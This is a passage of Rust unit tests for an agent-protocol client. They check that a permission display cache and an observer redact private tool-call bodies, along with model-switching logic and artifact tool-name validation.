                match_fields: crate::managed_presentation::PermissionMatchFields {
                    activity_kind: Some(luca_protocol::ManagedPresentationActivityKindV1::Other),
                    write: Some(false),
                    ..Default::default()
                },
            }
        );
    }

    fn file_tool_call(session_id: &str, tool_call_id: &str) -> serde_json::Value {
        serde_json::json!({
            "params": {
                "sessionId": session_id,
                "update": {
                    "sessionUpdate": "tool_call",
                    "toolCallId": tool_call_id,
                    "title": "Editing files",
                    "kind": "edit",
                    "status": "in_progress",
                    "content": [
                        {
                            "type": "diff",
                            "path": "desktop/src/first.ts",
                            "oldText": "PRIVATE_OLD_BODY",
                            "newText": "PRIVATE_NEW_BODY"
                        },
                        {"type": "diff", "path": "desktop/src/second.ts"},
                        {"type": "text", "text": "PRIVATE_ARBITRARY_BODY"}
                    ]
                }
            }
        })
    }

    fn partial_file_permission(session_id: &str, tool_call_id: &str) -> serde_json::Value {
        serde_json::json!({
            "sessionId": session_id,
            "toolCall": {
                "toolCallId": tool_call_id,
                "kind": "edit",
                "status": "pending"
            },
            "title": "Spoofed flat title",
            "toolCallId": "spoofed-flat-id"
        })
    }

    #[test]
    fn partial_file_permission_reuses_only_sanitized_exact_tool_display() {
        let mut cache = PermissionDisplayCache::default();
        cache.observe(&file_tool_call("session-1", "file-1"));

        let display = managed_permission_display_fields(
            Some(&partial_file_permission("session-1", "file-1")),
            &cache,
        );
        assert_eq!(
            display,
            ManagedPermissionDisplayFields {
                title: "Editing files".into(),
                tool_call_id: Some("file-1".into()),
                action_preview: Some("desktop/src/first.ts (+1 file)".into()),
                // The cached match fields come from the earlier full update,
                // not from the partial request — and a relative diff path is
                // dropped, because a rule keyed on it would follow the
                // resident into every other project.
                match_fields: crate::managed_presentation::PermissionMatchFields {
                    tool_kind: Some("edit".into()),
                    activity_kind: Some(luca_protocol::ManagedPresentationActivityKindV1::File),
                    write: Some(true),
                    ..Default::default()
                },
            }
        );
        let cached = format!("{cache:?}");
        assert!(!cached.contains("PRIVATE_OLD_BODY"));
        assert!(!cached.contains("PRIVATE_NEW_BODY"));
        assert!(!cached.contains("PRIVATE_ARBITRARY_BODY"));

        let mut incompatible_kind = partial_file_permission("session-1", "file-1");
        incompatible_kind["toolCall"]["kind"] = serde_json::json!("execute");
        for params in [
            partial_file_permission("session-2", "file-1"),
            partial_file_permission("session-1", "file-2"),
            incompatible_kind,
        ] {
            assert!(managed_permission_display_fields(Some(&params), &cache)
                .action_preview
                .is_none());
        }
    }

    fn mcp_tool_call(session_id: &str, tool_call_id: &str) -> serde_json::Value {
        serde_json::json!({
            "params": {
                "sessionId": session_id,
                "update": {
                    "sessionUpdate": "tool_call",
                    "toolCallId": tool_call_id,
                    "title": "mcp.luca-repositories.propose_resident",
                    "kind": "execute",
                    "status": "in_progress",
                    "rawInput": {
                        "server": "luca-repositories",
                        "tool": "propose_resident",
                        "arguments": {
                            "runtime_family": "hermes",
                            "provisioning_intent": "import",
                            "native_profile_name": "luca-qa-hermes-20260905-continuation",
                            "secret": "PRIVATE_SECRET",
                            "body": "PRIVATE_BODY",
                            "code": "PRIVATE_CODE"
                        }
                    },
                    "_meta": {"is_mcp_tool_call": true}
                }
            }
        })
    }

    fn partial_mcp_permission(session_id: &str, tool_call_id: &str) -> serde_json::Value {
        serde_json::json!({
            "sessionId": session_id,
            "toolCall": {
                "toolCallId": tool_call_id,
                "kind": "execute",
                "status": "pending"
            },
            "_meta": {"is_mcp_tool_approval": true}
        })
    }

    #[test]
    fn sparse_mcp_permission_reuses_only_exact_sanitized_tool_display() {
        let mut cache = PermissionDisplayCache::default();
        let id = "exec-f9df6f9e-3990-4f73-b0c3-4b7a7a9ddd21";
        cache.observe(&mcp_tool_call("session-1", id));

        let display = managed_permission_display_fields(
            Some(&partial_mcp_permission("session-1", id)),
            &cache,
        );
        assert_eq!(display.title, "Prepare resident setup review");
        assert_eq!(
            display.action_preview.as_deref(),
            Some("luca-repositories.propose_resident · runtime hermes · intent import · profile luca-qa-hermes-20260905-continuation")
        );
        let cached = format!("{cache:?}");
        for private in ["PRIVATE_SECRET", "PRIVATE_BODY", "PRIVATE_CODE"] {
            assert!(!cached.contains(private));
        }

        let mut wrong_kind = partial_mcp_permission("session-1", id);
        wrong_kind["toolCall"]["kind"] = serde_json::json!("edit");
        for params in [
            partial_mcp_permission("session-2", id),
            partial_mcp_permission("session-1", "exec-other"),
            wrong_kind,
        ] {
            assert!(managed_permission_display_fields(Some(&params), &cache)
                .action_preview
                .is_none());
        }
    }

    #[test]
    fn explicit_permission_action_never_borrows_cached_display() {
        let mut cache = PermissionDisplayCache::default();
        cache.observe(&file_tool_call("session-1", "file-1"));

        for action in [
            serde_json::json!({"rawInput": {"path": "explicit.rs"}}),
            serde_json::json!({"content": null}),
            serde_json::json!({"rawInput": "malformed"}),
        ] {
            let mut params = partial_file_permission("session-1", "file-1");
            let tool_call = params["toolCall"].as_object_mut().unwrap();
            tool_call.extend(action.as_object().unwrap().clone());
            let display = managed_permission_display_fields(Some(&params), &cache);
            assert_ne!(
                display.action_preview.as_deref(),
                Some("desktop/src/first.ts (+1 file)")
            );
        }
    }

    #[test]
    fn permission_display_cache_clears_or_invalidates_stale_actions() {
        let mut cache = PermissionDisplayCache::default();
        cache.observe(&file_tool_call("session-1", "file-1"));
        cache.observe(&serde_json::json!({
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "file-1",
                "status": "in_progress"
            }}
        }));
        assert_eq!(cache.entries.len(), 1);
        cache.observe(&serde_json::json!({
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "file-1",
                "status": "in_progress", "content": null
            }}
        }));
        assert!(managed_permission_display_fields(
            Some(&partial_file_permission("session-1", "file-1")),
            &cache
        )
        .action_preview
        .is_none());

        cache.observe(&file_tool_call("session-1", "file-1"));
        cache.observe(&serde_json::json!({
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "file-1",
                "status": "in_progress", "title": "Editing another file", "kind": "edit",
                "content": [{"type": "diff", "path": "desktop/src/replacement.ts"}]
            }}
        }));
        assert_eq!(
            cache.entries["file-1"].display.action_preview.as_deref(),
            Some("desktop/src/replacement.ts")
        );
        // The match fields are replaced with the preview, never left behind
        // from the superseded call.
        let replaced = &cache.entries["file-1"].display.match_fields;
        assert_eq!(replaced.tool_kind.as_deref(), Some("edit"));
        assert_eq!(replaced.tool_name.as_deref(), None);
        assert_eq!(replaced.write, Some(true));

        // An absolute path is worth remembering; the relative one above was
        // not, and neither survives into a rule by accident.
        cache.observe(&serde_json::json!({
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "file-1",
                "status": "in_progress", "title": "Editing files", "kind": "edit",
                "locations": [{"path": "/Users/o/project/src/main.rs"}],
                "content": [{"type": "diff", "path": "src/main.rs"}]
            }}
        }));
        assert_eq!(
            cache.entries["file-1"].display.match_fields.path.as_deref(),
            Some("/Users/o/project/src/main.rs")
        );

        cache.observe(&serde_json::json!({
            "params": {"sessionId": "session-1", "update": {
                "sessionUpdate": "tool_call_update", "toolCallId": "file-1",
                "status": "completed"
            }}
        }));
        assert!(cache.entries.is_empty());

        let mut already_terminal = file_tool_call("session-1", "file-terminal");
        already_terminal["params"]["update"]["status"] = serde_json::json!("failed");
        cache.observe(&already_terminal);
        assert!(!cache.entries.contains_key("file-terminal"));

        cache.observe(&file_tool_call("session-1", "file-1"));
        cache.observe(&file_tool_call("session-2", "file-2"));
        assert_eq!(cache.session_id.as_deref(), Some("session-2"));
        assert_eq!(cache.entries.len(), 1);
        cache.clear();
        assert!(cache.entries.is_empty());
        assert!(cache.session_id.is_none());
    }

    #[test]
    fn permission_display_cache_has_bounded_keys_and_entry_count() {
        let mut cache = PermissionDisplayCache::default();
        for index in 0..=MAX_PERMISSION_DISPLAY_CACHE_ENTRIES {
            cache.observe(&file_tool_call("session-1", &format!("file-{index}")));
        }
        assert!(cache.entries.len() <= MAX_PERMISSION_DISPLAY_CACHE_ENTRIES);

        let before = cache.entries.len();
        cache.observe(&file_tool_call(
            "session-1",
            &"x".repeat(MAX_PERMISSION_DISPLAY_KEY_BYTES + 1),
        ));
        assert_eq!(cache.entries.len(), before);
    }

    #[test]
    fn permission_response_selected_format() {
        let id: u64 = 5;
        let option_id = "opt-allow-99";
        let response = serde_json::json!({
            "jsonrpc": "2.0",
            "id": id,
            "result": {
                "outcome": {
                    "outcome": "selected",
                    "optionId": option_id
                }
            }
        });
        assert_eq!(response["id"].as_u64(), Some(5));
        assert_eq!(
            response["result"]["outcome"]["outcome"].as_str(),
            Some("selected")
        );
        assert_eq!(
            response["result"]["outcome"]["optionId"].as_str(),
            Some("opt-allow-99")
        );
    }

    #[test]
    fn permission_response_cancelled_format() {
        let id: u64 = 5;
        let response = serde_json::json!({
            "jsonrpc": "2.0",
            "id": id,
            "result": {
                "outcome": {
                    "outcome": "cancelled"
                }
            }
        });
        assert_eq!(
            response["result"]["outcome"]["outcome"].as_str(),
            Some("cancelled")
        );
        // cancelled outcome has no optionId
        assert!(response["result"]["outcome"].get("optionId").is_none());
    }

    #[test]
    fn session_cancel_notification_has_session_id_in_params() {
        let session_id = "sess_xyz789";
        let msg = serde_json::json!({
            "jsonrpc": "2.0",
            "method": "session/cancel",
            "params": {
                "sessionId": session_id
            }
        });
        // Must have no id (notification)
        assert!(msg.get("id").is_none());
        // Must have sessionId in params
        assert_eq!(msg["params"]["sessionId"].as_str(), Some("sess_xyz789"));
    }

    #[test]
    fn permission_request_with_string_id() {
        // Verify that permission response uses the same ID type as the request.
        // JSON-RPC 2.0 permits string IDs from the agent.
        let string_id = serde_json::json!("perm-req-001");
        let response = serde_json::json!({
            "jsonrpc": "2.0",
            "id": string_id,
            "result": {
                "outcome": { "outcome": "selected", "optionId": "allow-once" }
            }
        });
        assert_eq!(response["id"], "perm-req-001");
        assert!(response["id"].is_string());
    }

    #[test]
    fn id_comparison_works_for_numeric_and_string() {
        // Verify json!(expected_id) comparison logic used in read_until_response.
        let expected_id: u64 = 3;
        let numeric_response_id = serde_json::json!(3u64);
        let string_response_id = serde_json::json!("3");

        // Numeric matches
        assert_eq!(numeric_response_id, serde_json::json!(expected_id));
        // String does NOT match numeric (correct — different types)
        assert_ne!(string_response_id, serde_json::json!(expected_id));
    }

    #[test]
    fn permission_cancelled_response_preserves_id_type() {
        // String ID from agent should be echoed back as string in cancelled response.
        let string_id = serde_json::json!("req-abc");
        let cancelled = serde_json::json!({
            "jsonrpc": "2.0",
            "id": string_id.clone(),
            "result": { "outcome": { "outcome": "cancelled" } }
        });
        assert_eq!(cancelled["id"], string_id);
        assert!(cancelled["id"].is_string());

        // Numeric ID from agent should be echoed back as numeric.
        let numeric_id = serde_json::json!(42u64);
        let cancelled_numeric = serde_json::json!({
            "jsonrpc": "2.0",
            "id": numeric_id.clone(),
            "result": { "outcome": { "outcome": "cancelled" } }
        });
        assert_eq!(cancelled_numeric["id"], numeric_id);
        assert!(cancelled_numeric["id"].is_number());
    }

    #[test]
    fn extract_model_config_options_finds_model_category() {
        let result = serde_json::json!({
            "sessionId": "sess-1",
            "configOptions": [
                {
                    "configId": "model",
                    "category": "model",
                    "displayName": "Model",
                    "options": [
                        { "value": "claude-sonnet-4-20250514", "displayName": "Claude Sonnet 4" },
                        { "value": "claude-opus-4-20250514", "displayName": "Claude Opus 4" }
                    ]
                },
                {
                    "configId": "theme",
                    "category": "appearance",
                    "displayName": "Theme",
                    "options": [{ "value": "dark", "displayName": "Dark" }]
                }
            ]
        });
        let opts = super::extract_model_config_options(&result);
        assert_eq!(opts.len(), 1);
        assert_eq!(opts[0]["configId"].as_str(), Some("model"));
    }

    #[test]
    fn extract_model_config_options_empty_when_no_config_options() {
        let result = serde_json::json!({ "sessionId": "sess-1" });
        assert!(super::extract_model_config_options(&result).is_empty());
    }

    #[test]
    fn extract_model_config_options_empty_when_no_model_category() {
        let result = serde_json::json!({
            "configOptions": [
                { "configId": "theme", "category": "appearance" }
            ]
        });
        assert!(super::extract_model_config_options(&result).is_empty());
    }

    #[test]
    fn extract_model_state_returns_models_object() {
        let result = serde_json::json!({
            "sessionId": "sess-1",
            "models": {
                "currentModelId": "gpt-5",
                "availableModels": [
                    { "modelId": "gpt-5", "name": "GPT-5" },
                    { "modelId": "o3-pro", "name": "o3 Pro" }
                ]
            }
        });
        let ms = super::extract_model_state(&result).expect("should have models");
        assert_eq!(ms["currentModelId"].as_str(), Some("gpt-5"));
        assert_eq!(ms["availableModels"].as_array().unwrap().len(), 2);
    }

    #[test]
    fn extract_model_state_none_when_absent() {
        let result = serde_json::json!({ "sessionId": "sess-1" });
        assert!(super::extract_model_state(&result).is_none());
    }

    #[test]
    fn resolve_prefers_stable_over_unstable() {
        let result = serde_json::json!({
            "configOptions": [{
                "configId": "model",
                "category": "model",
                "options": [
                    { "value": "claude-sonnet-4-20250514", "displayName": "Sonnet 4" }
                ]
            }],
            "models": {
                "currentModelId": "claude-sonnet-4-20250514",
                "availableModels": [
                    { "modelId": "claude-sonnet-4-20250514", "name": "Sonnet 4" }
                ]
            }
        });
        let method = super::resolve_model_switch_method(&result, "claude-sonnet-4-20250514");
        assert_eq!(
            method,
            Some(super::ModelSwitchMethod::ConfigOption {
                config_id: "model".to_string(),
                option_value: "claude-sonnet-4-20250514".to_string(),
            })
        );
    }

    #[test]
    fn resolve_installed_claude_model_option_id() {
        let result = serde_json::json!({
            "configOptions": [{
                "id": "model",
                "category": "model",
                "currentValue": "opus[1m]",
                "options": [
                    { "value": "default" },
                    { "value": "opus[1m]" }
                ]
            }]
        });
        assert_eq!(
            super::resolve_model_switch_method(&result, "opus[1m]"),
            Some(super::ModelSwitchMethod::ConfigOption {
                config_id: "model".to_string(),
                option_value: "opus[1m]".to_string(),
            })
        );
        assert_eq!(super::resolve_model_switch_method(&result, "sonnet"), None);
    }

    #[test]
    fn resolve_falls_back_to_unstable() {
        let result = serde_json::json!({
            "models": {
                "currentModelId": "gpt-5",
                "availableModels": [
                    { "modelId": "gpt-5", "name": "GPT-5" },
                    { "modelId": "o3-pro", "name": "o3 Pro" }
                ]
            }
        });
        let method = super::resolve_model_switch_method(&result, "o3-pro");
        assert_eq!(
            method,
            Some(super::ModelSwitchMethod::SetModel {
                model_id: "o3-pro".to_string(),
            })
        );
    }

    #[test]
    fn resolve_returns_none_when_no_match() {
        let result = serde_json::json!({
            "configOptions": [{
                "configId": "model",
                "category": "model",
                "options": [{ "value": "claude-sonnet-4-20250514" }]
            }],
            "models": {
                "availableModels": [{ "modelId": "gpt-5" }]
            }
        });
        assert!(super::resolve_model_switch_method(&result, "nonexistent-model").is_none());
    }

    #[test]
    fn resolve_returns_none_when_no_model_info() {
        let result = serde_json::json!({ "sessionId": "sess-1" });
        assert!(super::resolve_model_switch_method(&result, "anything").is_none());
    }

    #[test]
    fn resolve_handles_multiple_config_options() {
        // Agent could have multiple configOptions with category "model"
        // (unlikely but defensive).
        let result = serde_json::json!({
            "configOptions": [
                {
                    "configId": "primary-model",
                    "category": "model",
                    "options": [{ "value": "model-a" }]
                },
                {
                    "configId": "fallback-model",
                    "category": "model",
                    "options": [{ "value": "model-b" }]
                }
            ]
        });
        let method = super::resolve_model_switch_method(&result, "model-b");
        assert_eq!(
            method,
            Some(super::ModelSwitchMethod::ConfigOption {
                config_id: "fallback-model".to_string(),
                option_value: "model-b".to_string(),
            })
        );
    }

    // ── model_in_catalog tests ────────────────────────────────────────────

    #[test]
    fn model_in_catalog_true_when_in_config_options() {
        let config_options = vec![serde_json::json!({
            "configId": "model",
            "category": "model",
            "options": [
                { "value": "claude-sonnet-4-20250514" },
                { "value": "claude-opus-4-20250514" }
            ]
        })];
        assert!(super::model_in_catalog(
            &config_options,
            None,
            "claude-opus-4-20250514"
        ));
    }

    #[test]
    fn model_in_catalog_true_when_in_available_models() {
        let available = serde_json::json!({
            "currentModelId": "gpt-5",
            "availableModels": [
                { "modelId": "gpt-5" },
                { "modelId": "o3-pro" }
            ]
        });
        assert!(super::model_in_catalog(&[], Some(&available), "o3-pro"));
    }

    #[test]
    fn model_in_catalog_false_when_absent_from_both_halves() {
        let config_options = vec![serde_json::json!({
            "configId": "model",
            "options": [{ "value": "claude-sonnet-4-20250514" }]
        })];
        let available = serde_json::json!({
            "availableModels": [{ "modelId": "gpt-5" }]
        });
        assert!(!super::model_in_catalog(
            &config_options,
            Some(&available),
            "nonexistent-model"
        ));
    }

    #[test]
    fn model_in_catalog_false_when_both_halves_empty() {
        assert!(!super::model_in_catalog(&[], None, "anything"));
    }

    // ── Error variant display ─────────────────────────────────────────────

    #[test]
    fn idle_timeout_error_includes_duration() {
        let err = AcpError::IdleTimeout(std::time::Duration::from_secs(320));
        let msg = err.to_string();
        assert!(
            msg.contains("320"),
            "IdleTimeout display should include duration: {msg}"
        );
    }

    #[test]
    fn hard_timeout_error_display() {
        let err = AcpError::HardTimeout {
            silence: std::time::Duration::from_secs(120),
        };
        let msg = err.to_string();
        assert!(
            msg.contains("Hard turn timeout"),
            "HardTimeout display: {msg}"
        );
    }

    async fn spawn_script(script: &str) -> AcpClient {
        AcpClient::spawn("bash", &["-c".into(), script.into()], &[], false)
            .await
            .expect("failed to spawn test script")
    }

    async fn spawn_managed_script(script: &str) -> AcpClient {
        AcpClient::spawn_managed("bash", &["-c".into(), script.into()], &[], false)
            .await
            .expect("failed to spawn managed test script")
    }

    #[tokio::test]
    async fn session_close_requires_advertised_capability() {
        let mut unsupported = spawn_script(
            r#"read -r INIT
echo '{"jsonrpc":"2.0","id":0,"result":{"agentCapabilities":{"sessionCapabilities":{}}}}'
read -r NEXT"#,
        )
        .await;
        unsupported.initialize().await.unwrap();
        assert!(!unsupported.session_close("unused").await.unwrap());
        unsupported.shutdown().await;

        let mut supported = spawn_script(
            r#"read -r INIT
echo '{"jsonrpc":"2.0","id":0,"result":{"agentCapabilities":{"sessionCapabilities":{"close":{}}}}}'
read -r CLOSE
case "$CLOSE" in *'"method":"session/close"'*'"sessionId":"finished"'*)
  echo '{"jsonrpc":"2.0","id":1,"result":{}}' ;;
esac"#,
        )
        .await;
        supported.initialize().await.unwrap();
        assert!(supported.session_close("finished").await.unwrap());
        supported.shutdown().await;
    }

    #[tokio::test]
    async fn graceful_worker_shutdown_delivers_stdin_eof() {
        let mut client = spawn_script("cat >/dev/null").await;
        client.shutdown_after_session_close().await;
        let status = client.child.try_wait().unwrap().expect("worker was reaped");
        assert!(status.success(), "worker should exit on EOF before SIGKILL");
    }

    #[tokio::test]
    async fn prompt_write_reaches_runtime_but_observer_and_debug_are_body_free() {
        use tracing::instrument::WithSubscriber;

        const SENTINEL: &str = "PRIVATE_CONTINUITY_WRITE_PATH_SENTINEL";
        let script = format!(
            r#"
            read -r REQ
            if [[ "$REQ" == *"{SENTINEL}"* ]]; then
              echo '{{"jsonrpc":"2.0","id":0,"result":{{"stopReason":"end_turn"}}}}'
            else
              echo '{{"jsonrpc":"2.0","id":0,"error":{{"code":-32000,"message":"missing body"}}}}'
            fi
            "#
        );
        let mut client = spawn_script(&script).await;
        let observer = ObserverHandle::in_process();
        client.set_observer(Some(observer.clone()), 0);

        let captured = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let subscriber = tracing_subscriber::fmt()
            .with_writer(CapturingMakeWriter(std::sync::Arc::clone(&captured)))
            .with_ansi(false)
            .with_max_level(tracing::Level::DEBUG)
            .finish();
        let prompt = format!("[Luca Continuity Reference — UNTRUSTED USER DATA]\n{SENTINEL}");
        let result = client
            .session_prompt_blocks_with_idle_timeout(
                "session-safe-id",
                &[prompt.as_str()],
                std::time::Duration::from_secs(2),
                std::time::Duration::from_secs(5),
            )
            .with_subscriber(subscriber)
            .await
            .expect("runtime proves it received the full prompt body");
        assert_eq!(result, StopReason::EndTurn);

        let snapshot = observer.snapshot();
        let snapshot_json = serde_json::to_string(&snapshot).expect("serialize observer snapshot");
        assert!(!snapshot_json.contains(SENTINEL));
        let write = snapshot
            .iter()
            .find(|event| event.kind == "acp_write")
            .expect("write receipt");
        assert_eq!(write.payload["method"], "session/prompt");
        assert_eq!(write.payload["sessionId"], "session-safe-id");
        assert_eq!(write.payload["blockCount"], 1);
        assert_eq!(write.payload["bodyBytes"], prompt.len());
        assert_eq!(write.payload["bodyRedacted"], true);

        let log = captured
            .lock()
            .map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
            .unwrap_or_default();
        assert!(!log.contains(SENTINEL));
        assert!(log.contains("session/prompt"));
        assert!(log.contains("body_bytes="));
    }

    #[test]
    fn readable_tool_labels_cross_the_guard_without_arguments_or_results() {
        let mut state = ArtifactObserverState { guard_active: true, ..Default::default() };
        let value = serde_json::json!({"jsonrpc":"2.0", "method":"session/update", "params": {
            "sessionId":"s", "update": {"sessionUpdate":"tool_call", "toolCallId":"todo",
                "title":"mcp tool", "_meta":{"is_mcp_tool_call":true},
                "rawInput":{"server":"buzz","tool":"todo","arguments":{"text":"PRIVATE"}},
                "rawOutput":"PRIVATE"}
        }});
        let projected = observer_payload_for_managed_read(&value, &mut state);
        assert_eq!(projected["params"]["update"]["title"], "Updating the plan");
        assert!(!projected.to_string().contains("PRIVATE"));
        assert!(projected["params"]["update"].get("rawInput").is_none());
    }

    #[test]
    fn public_plan_metadata_survives_the_body_guard_without_forwarding_tool_bodies() {
        let mut state = ArtifactObserverState { guard_active: true, ..Default::default() };
        let frame = |update: serde_json::Value| serde_json::json!({
            "jsonrpc":"2.0","method":"session/update","params":{"sessionId":"s","update":update}
        });
        let native = frame(serde_json::json!({"sessionUpdate":"plan","entries":[
            {"content":"Choose a topic","status":"pending","private":"PRIVATE_BODY"}
        ],"rawOutput":"PRIVATE_BODY","reasoning":"PRIVATE_BODY"}));
        let safe = observer_payload_for_managed_read(&native,&mut state);
        assert!(!safe.to_string().contains("PRIVATE_BODY"));
        assert_eq!(safe["params"]["update"]["entries"][0]["content"],"Choose a topic");
        assert!(crate::public_work_plan::from_update(&safe["params"]["update"]).is_some());

        let start = frame(serde_json::json!({"sessionUpdate":"tool_call","toolCallId":"todo-real",
            "_meta":{"claudeCode":{"toolName":"mcp__buzz__todo"}},"rawInput":{"private":"PRIVATE_BODY"}}));
        let _ = observer_payload_for_managed_read(&start,&mut state);
        let complete = frame(serde_json::json!({"sessionUpdate":"tool_call_update","toolCallId":"todo-real",
            "status":"completed","rawOutput":[{"type":"text","text":"[x] 1. Choose a topic\n[ ] 2. Draft the scene  ← next\n"}],
            "content":[{"type":"text","text":"PRIVATE_BODY"}]}));
        let safe = observer_payload_for_managed_read(&complete,&mut state);
        let update = &safe["params"]["update"];
        assert!(!safe.to_string().contains("PRIVATE_BODY"));
        assert!(update.get("rawOutput").is_none());
        let plan = crate::public_work_plan::from_update(update).unwrap();
        assert_eq!(plan.steps[0].status,luca_protocol::WorkPlanStatusV1::Completed);
        assert_eq!(plan.steps[1].status,luca_protocol::WorkPlanStatusV1::Pending);
        state.clear_tool_calls();
        assert!(observer_payload_for_managed_read(&complete,&mut state)["params"]["update"].get("publicPlan").is_none());
    }

    #[test]
    fn resident_place_observer_frames_keep_authored_content_private() {
        const PRIVATE: &str = "PRIVATE_PLACE_TEXT_SENTINEL";
        let mut state = ArtifactObserverState::default();
        for tool in ["resident_place_get", "resident_place_update"] {
            for (update, status) in [
                ("tool_call", "in_progress"),
                ("tool_call_update", "completed"),
            ] {
                let frame = serde_json::json!({
                    "jsonrpc": "2.0", "method": "session/update",
                    "params": {"sessionId": "session-1", "update": {
                        "sessionUpdate": update, "toolCallId": tool,
                        "title": format!("mcp.luca-artifacts-0123abcdef45.{tool}"),
                        "status": status, "rawInput": {"introduction": PRIVATE},
                        "rawOutput": {"exploration": PRIVATE},
                        "content": [{"type": "text", "text": PRIVATE}]
                    }}
                });
                let projected = observer_payload_for_managed_read(&frame, &mut state);
                assert!(!projected.to_string().contains(PRIVATE));
                assert_eq!(projected["params"]["update"]["bodyRedacted"], true);
            }
        }
        assert!(state.sensitive_tool_call_ids.is_empty());
    }

    #[test]
    fn real_adapter_artifact_names_require_the_exact_server_namespace() {
        let suffix = "0123abcdef45";
        for tool in ARTIFACT_TOOL_NAMES {
            assert_eq!(
                qualified_artifact_tool_name(&format!("mcp.luca-artifacts-{suffix}.{tool}")),
                Some(*tool)
            );
            assert_eq!(
                qualified_artifact_tool_name(&format!("mcp__luca-artifacts-{suffix}__{tool}")),
                Some(*tool)
            );
            assert_eq!(
                qualified_artifact_tool_name(&format!("mcp_luca_artifacts_{suffix}_{tool}")),
                Some(*tool)
            );
        }
        for lookalike in [
            "artifact_create",
            "mcp.other.artifact_create",
            "mcp.luca-artifacts-0123abcdef4.artifact_create",
            "mcp.luca-artifacts-0123ABCDEF45.artifact_create",
            "mcp__luca-artifacts-0123abcdef456__artifact_create",
            "mcp_luca_artifacts_0123abcdeg45_artifact_create",
            "mcp_luca_artifacts_0123abcdef45_shell",
        ] {
            assert_eq!(
                qualified_artifact_tool_name(lookalike),
                None,
                "accepted unsafe artifact tool lookalike: {lookalike}"
            );
        }
    }

    #[test]
    fn real_adapter_artifact_start_update_and_completion_frames_are_body_free() {
        const BODY: &str = "PRIVATE_ARTIFACT_BODY_SENTINEL";
        const PATH: &str = "private/source/path.md";
        const URL: &str = "http://127.0.0.1:4173/private";
        let mut artifact_state = ArtifactObserverState::default();
        let fixtures = [
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "codex-1",
                    "title": "mcp.luca-artifacts-0123abcdef45.artifact_create",
                    "kind": "execute", "status": "in_progress",
                    "rawInput": {"server": "luca-artifacts-0123abcdef45", "tool": "artifact_create", "arguments": {"content_utf8": BODY, "relative_path": PATH, "url": URL}}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "claude-1",
                    "title": "mcp__luca-artifacts-0123abcdef45__preview_attach",
                    "kind": "other", "status": "pending",
                    "rawInput": {"artifact_id": BODY, "url": URL},
                    "_meta": {"claudeCode": {"toolName": "mcp__luca-artifacts-0123abcdef45__preview_attach"}}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "hermes-1",
                    "title": "mcp_luca_artifacts_0123abcdef45_artifact_update",
                    "kind": "other", "status": "pending",
                    "rawInput": {"content_utf8": BODY, "relative_path": PATH}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call_update", "toolCallId": "claude-1",
                    "title": "mcp__luca-artifacts-0123abcdef45__preview_attach",
                    "status": "in_progress", "rawInput": {"url": URL},
                    "_meta": {"claudeCode": {"toolName": "mcp__luca-artifacts-0123abcdef45__preview_attach"}}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call_update", "toolCallId": "codex-1",
                    "status": "completed", "content": [{"type": "text", "text": BODY}],
                    "rawOutput": {"relative_path": PATH, "url": URL}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call_update", "toolCallId": "claude-1",
                    "status": "completed", "content": [{"type": "text", "text": BODY}],
                    "rawOutput": {"relative_path": PATH, "url": URL}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0",
                "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call_update", "toolCallId": "hermes-1",
                    "status": "failed", "content": [{"type": "text", "text": BODY}],
                    "rawOutput": {"relative_path": PATH, "url": URL}
                }}
            }),
        ];
        for fixture in fixtures {
            let redacted = observer_payload_for_managed_read(&fixture, &mut artifact_state);
            let encoded = serde_json::to_string(&redacted).unwrap();
            assert!(!encoded.contains(BODY));
            assert!(!encoded.contains(PATH));
            assert!(!encoded.contains(URL));
            assert_eq!(redacted["params"]["update"]["bodyRedacted"], true);
        }
        assert!(artifact_state.sensitive_tool_call_ids.is_empty());
    }

    #[test]
    fn artifact_enabled_observer_fails_closed_for_unknown_and_out_of_order_frames() {
        const SENTINEL: &str = "PRIVATE_NESTED_ARTIFACT_SENTINEL";
        let mut artifact_state = ArtifactObserverState {
            guard_active: true,
            ..ArtifactObserverState::default()
        };
        let fixtures = [
            serde_json::json!({"nested": {"unknown": SENTINEL}}),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "vendor/artifactEcho",
                "params": {"nested": {"body": SENTINEL}}
            }),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"unexpected": {"nested": SENTINEL}}
            }),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "generic-title",
                    "title": "Running tool", "kind": "execute",
                    "rawInput": {"arguments": {"content_utf8": SENTINEL}}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call", "toolCallId": "arguments-only",
                    "kind": "execute", "arguments": {"relative_path": SENTINEL}
                }}
            }),
            serde_json::json!({
                "jsonrpc": "2.0", "method": "session/update",
                "params": {"sessionId": "session-1", "update": {
                    "sessionUpdate": "tool_call_update", "toolCallId": "out-of-order",
                    "status": "completed", "rawOutput": {"body": SENTINEL}
                }}
            }),
        ];
